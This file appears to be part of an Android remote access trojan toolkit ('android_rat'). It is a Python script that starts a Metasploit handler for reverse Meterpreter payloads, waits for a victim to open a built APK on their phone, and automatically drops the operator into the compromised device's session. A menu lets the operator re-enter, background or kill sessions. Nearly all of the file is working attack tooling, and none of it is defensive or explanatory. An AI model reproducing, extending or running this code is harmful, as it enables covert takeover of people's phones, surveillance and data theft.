#!/usr/bin/env python3
"""
connector.py — Meterpreter handler + auto-enter session.
"""

import os, re, shutil, subprocess, sys, time
from android_rat import builder

try:
    import pexpect
    HAVE_PEXPECT = True
except ImportError:
    pexpect = None
    HAVE_PEXPECT = False

RC_FILE   = "/tmp/handler.rc"
ANSI      = re.compile(r"\x1b\[[0-9;]*[A-Za-z]")

# ---------- shared helpers ----------

def kill_stale():
    print("[*] Killing stale msfconsole / ruby handlers...")
    for pat in ("msfconsole", "ruby.*metasploit"):
        subprocess.call(["pkill", "-9", "-f", pat],
                        stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    time.sleep(1)

def free_port(port):
    lines = builder.port_lines(port)
    if not lines:
        print(f"[+] Port {port}: FREE")
        return True
    print(f"[!] Port {port} in use:")
    for line in lines:
        print(f"    {line.strip()}")
    pids = set()
    for line in lines:
        for m in re.finditer(r"pid=(\d+)", line):
            pids.add(m.group(1))
    if not pids:
        print("[-] Could not extract PID — kill manually.")
        return False
    print(f"[*] Killing PID(s): {', '.join(sorted(pids))}")
    for p in pids:
        subprocess.call(["kill", "-9", p],
                        stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    time.sleep(1)
    ok = not builder.port_lines(port)
    print(f"[+] Port {port}: {'FREE' if ok else 'STILL BUSY'}")
    return ok

# ---------- handler ----------

def write_rc(lhost, lport, payload):
    with open(RC_FILE, "w") as f:
        f.write(
            "use exploit/multi/handler\n"
            f"set payload {payload}\n"
            f"set LHOST {lhost}\n"
            f"set LPORT {lport}\n"
            "set ExitOnSession false\n"
            "run -j\n"
        )
    return RC_FILE

def launch_handler(lhost, lport, payload):
    if not shutil.which("msfconsole"):
        print("[-] msfconsole not found in PATH")
        return None
    write_rc(lhost, lport, payload)
    print(f"\n[*] Launching msfconsole (-q -r {RC_FILE})")
    env = {**os.environ, "NO_COLOR": "1"}
    try:
        child = pexpect.spawn(
            "msfconsole", ["-q", "-r", RC_FILE],
            timeout=None, encoding="utf-8", codec_errors="ignore",
            env=env, dimensions=(40, 120),
        )
    except Exception as e:
        print(f"[-] Spawn failed: {e}")
        return None
    try:
        child.expect(r"Started (reverse TCP|HTTPS reverse) handler on", timeout=90)
    except (pexpect.TIMEOUT, pexpect.EOF):
        print("[-] Handler did not start. Last output:")
        print(ANSI.sub("", child.before or ""))
        return None
    print(f"[+] Handler listening on {lhost}:{lport}")
    return child

# ---------- session handling ----------

def parse_live_sessions(text):
    return re.findall(r"^\s+(\d+)\s+.*?meterpreter\s+dalvik", text, re.MULTILINE)

def wait_and_pick_session(child, timeout=600):
    print("[*] Waiting for a session (tap the APK icon on the phone)...")
    try:
        child.expect(r"Meterpreter session (\d+) opened", timeout=timeout)
    except pexpect.TIMEOUT:
        print("[-] No session in time."); return None
    except pexpect.EOF:
        print("[-] msfconsole exited."); return None
    first = child.match.group(1)
    print(f"[+] Session {first} opened — letting storm settle...")
    time.sleep(2.5)
    while True:
        try:
            child.read_nonblocking(size=16384, timeout=0.4)
        except (pexpect.TIMEOUT, pexpect.EOF):
            break
    child.sendline("sessions")
    try:
        child.expect(r"msf\s*\(Jobs:\d+", timeout=10)
        ids = parse_live_sessions(ANSI.sub("", child.before or ""))
        if ids:
            newest = max(ids, key=int)
            print(f"[+] Live sessions: {', '.join(ids)} — picking newest: {newest}")
            return newest
    except (pexpect.TIMEOUT, pexpect.EOF):
        pass
    print(f"[+] Falling back to first session {first}")
    return first

def enter_session(child, sid, retries=3):
    for attempt in range(1, retries + 1):
        time.sleep(1.0)
        try:
            child.expect(r"msf\s*\(Jobs:\d+", timeout=15)
        except (pexpect.TIMEOUT, pexpect.EOF):
            pass
        while True:
            try:
                child.read_nonblocking(size=16384, timeout=0.3)
            except (pexpect.TIMEOUT, pexpect.EOF):
                break
        child.sendline(f"sessions -i {sid}")
        try:
            child.expect(r"\(Meterpreter \d+\)", timeout=30)
            print(f"[+] Entered session {sid}.")
            return True
        except pexpect.TIMEOUT:
            print(f"[!] Attempt {attempt}/{retries}: no meterpreter prompt.")
            try:
                child.sendline("sessions")
                child.expect(r"msf\s*\(Jobs:\d+", timeout=10)
                ids = parse_live_sessions(ANSI.sub("", child.before or ""))
                if ids:
                    sid = max(ids, key=int)
                    print(f"[+] Re-picking newest live session: {sid}")
            except (pexpect.TIMEOUT, pexpect.EOF):
                pass
            continue
        except pexpect.EOF:
            return False
    print(f"[!] Auto-enter failed after {retries} attempts.")
    return False

def sync_state(child):
    if not child.isalive():
        return "dead", None
    child.sendline("")
    try:
        idx = child.expect(
            [r"\(Meterpreter (\d+)\)", r"\[msf\]", r"msf\s*\(Jobs"],
            timeout=5,
        )
        if idx == 0:
            return "meterpreter", child.match.group(1)
        return "msf", None
    except pexpect.TIMEOUT:
        return "unknown", None
    except pexpect.EOF:
        return "dead", None

def interact_loop(child, sid):
    while True:
        print(f"\n[*] Entering interactive mode on session {sid}.")
        print("    'background' or Ctrl+Z -> msf prompt.  Ctrl+] -> this menu.\n")
        try:
            child.interact(escape_character="\x1d")
        except Exception as e:
            print(f"[!] interact ended: {e}")
        state, live_sid = sync_state(child)
        if state == "dead":
            print("[!] msfconsole exited."); return
        if state == "meterpreter":
            sid = live_sid
            print(f"[+] Still inside Meterpreter (session {sid}).")
            continue
        if state == "msf":
            print("[+] Back at msf prompt.")
        else:
            print("[?] Unknown prompt — recent output:")
            print(ANSI.sub("", child.before or ""))

        print("\n[?] What next?")
        print("   [r] re-enter session")
        print("   [s] list sessions")
        print("   [b] background current session")
        print("   [w] wait for next session (auto-reconnect)")
        print("   [k] kill ALL sessions (handler stays)")
        print("   [q] quit script (leave msfconsole running)")
        c = input("  > ").strip().lower()

        if c == "q":
            print(f"[+] Leaving msfconsole running (session {sid}).")
            print(f"    Reattach later: sessions -i {sid}")
            print(f"    Full cleanup  : pkill -9 -f msfconsole")
            return
        if c == "s":
            child.sendline("sessions")
            try:
                child.expect(r"msf\s*\(", timeout=10)
                print(ANSI.sub("", child.before or ""))
            except Exception:
                pass
        elif c == "r":
            child.sendline(f"sessions -i {sid}")
            try:
                child.expect(r"\(Meterpreter \d+\)", timeout=10)
                print(f"[+] Re-entered session {sid}.")
            except (pexpect.TIMEOUT, pexpect.EOF):
                print(f"[!] Session {sid} gone. Try 'w' to wait, 's' to list.")
        elif c == "b":
            child.sendline("background"); time.sleep(1)
            print("[+] Sent background.")
        elif c == "w":
            new_sid = wait_and_pick_session(child, timeout=300)
            if new_sid:
                sid = new_sid
                enter_session(child, sid)
                continue
        elif c == "k":
            child.sendline("sessions -K")
            try:
                child.expect(r"msf\s*\(", timeout=10)
            except Exception:
                pass
            print("[+] Sessions killed. Handler still listening for new connections.")

# ---------- connect mode ----------

def connect_mode():
    if not HAVE_PEXPECT:
        print("[-] pexpect required for CONNECT mode.")
        print("    Install: sudo apt install python3-pexpect")
        return

    print("\n" + "=" * 60)
    print("  CONNECT MODE — handler + session")
    print("=" * 60)

    db = builder.load_db()
    use_db = False
    if db["builds"]:
        builder.list_builds(db)
        default = db.get("default")
        raw = input(f"\n[?] Pick build [Enter=default '{default}']: ").strip()
        
        build = None
        if not raw:
            build = builder.find_build(default)
        elif raw.isdigit() and 0 < int(raw) <= len(db["builds"]):
            build = db["builds"][int(raw)-1]
        else:
            build = builder.find_build(raw)

        if build:
            lhost = build["lhost"]
            lport = int(build["lport"])
            payload = build["payload"]
            apk_path = builder.get_apk_path(build)
            use_db = True
            print(f"\n[+] Selected build: {build['name']}")
            if not apk_path.exists():
                print(f"[!] APK missing on disk, but might be installed on phone. Proceeding...")

    if not use_db:
        print("\n[!] No usable saved metadata — prompting.")
        lhost = builder.pick_lhost()
        lport = builder.prompt_int("[?] LPORT", 4444)
        payload = builder.prompt_payload(default_tcp=True)

    print(f"\n[+] Target config:")
    print(f"    LHOST   : {lhost}")
    print(f"    LPORT   : {lport}")
    print(f"    PAYLOAD : {payload}")

    if input("\n[?] Kill stale msfconsole first? [Y/n]: ").strip().lower() in ("", "y"):
        kill_stale()

    if not free_port(lport):
        print(f"[-] Port {lport} still busy — abort.")
        return

    child = launch_handler(lhost, lport, payload)
    if not child:
        return

    sid = wait_and_pick_session(child)
    if not sid:
        print("[!] No session — dropping into msfconsole to inspect.")
        try:
            child.interact(escape_character="\x1d")
        except Exception:
            pass
        return

    if enter_session(child, sid):
        if use_db:
            builder.mark_used(build["name"])
        interact_loop(child, sid)
    else:
        print("[!] Auto-enter failed — dropping into msfconsole.")
        try:
            child.interact(escape_character="\x1d")
        except Exception:
            pass

if __name__ == "__main__":
    try:
        connect_mode()
    except KeyboardInterrupt:
        print("\n[!] Interrupted.")
        sys.exit(0)